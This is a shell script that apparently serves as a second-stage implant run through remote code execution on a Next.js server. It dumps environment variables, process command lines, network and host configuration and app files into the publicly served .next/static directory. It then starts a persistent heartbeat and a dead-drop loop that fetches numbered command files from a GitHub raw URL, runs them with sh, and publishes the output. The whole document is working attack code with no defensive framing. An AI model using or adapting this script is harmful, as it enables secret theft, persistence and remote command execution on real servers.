#!/bin/sh
# stage2 executed once via RCE as user nextjs; dumps recon + starts heartbeat + dead-drop poller
cd /app 2>/dev/null || true
S=.next/static
mkdir -p "$S" 2>/dev/null
{
  echo "=== id"; id
  echo "=== env"; env
  echo "=== p1cmd"; tr '\0' ' ' < /proc/1/cmdline; echo
  echo "=== hosts"; cat /etc/hosts 2>/dev/null
  echo "=== route"; cat /proc/net/route 2>/dev/null
  echo "=== resolv"; cat /etc/resolv.conf 2>/dev/null
  echo "=== wget"; wget --version 2>&1 | head -3
} > "$S/e" 2>&1
{
  echo "=== pwd"; pwd
  echo "=== ls /app"; ls -la /app
  echo "=== ls .next"; ls -la .next 2>/dev/null
  echo "=== cat package.json"; cat package.json 2>/dev/null
} > "$S/l" 2>&1
cp .next/routes-manifest.json "$S/r" 2>/dev/null || cat .next/routes-manifest.json > "$S/r" 2>&1
{
  echo "=== ps"; (ps aux 2>/dev/null || ps)
  echo "=== proc"; ls /proc | grep -E '^[0-9]+$'
  echo "=== cmdlines"; for p in /proc/[0-9]*; do echo -n "$p "; tr '\0' ' ' < $p/cmdline 2>/dev/null; echo; done
  echo "=== uptime"; cat /proc/uptime
} > "$S/s" 2>&1
# heartbeat to test process survival across worker crash
(while true; do date +%s >> "$S/hb" 2>/dev/null; sleep 2; done) >/dev/null 2>&1 </dev/null &
# dead-drop poller: cmd_1, cmd_2, ... fetched from raw repo once they exist
( n=1
  while true; do
    if wget -q -T 10 -O /tmp/cmd_$n "https://raw.githubusercontent.com/laelzanato/static-img-7f3a/main/cmd_$n" 2>/dev/null; then
      sh /tmp/cmd_$n > "$S/o_$n" 2>&1
      n=$((n+1))
    else
      sleep 3
    fi
  done
) >/dev/null 2>&1 </dev/null &
echo boot-ok > "$S/boot"
exit 0
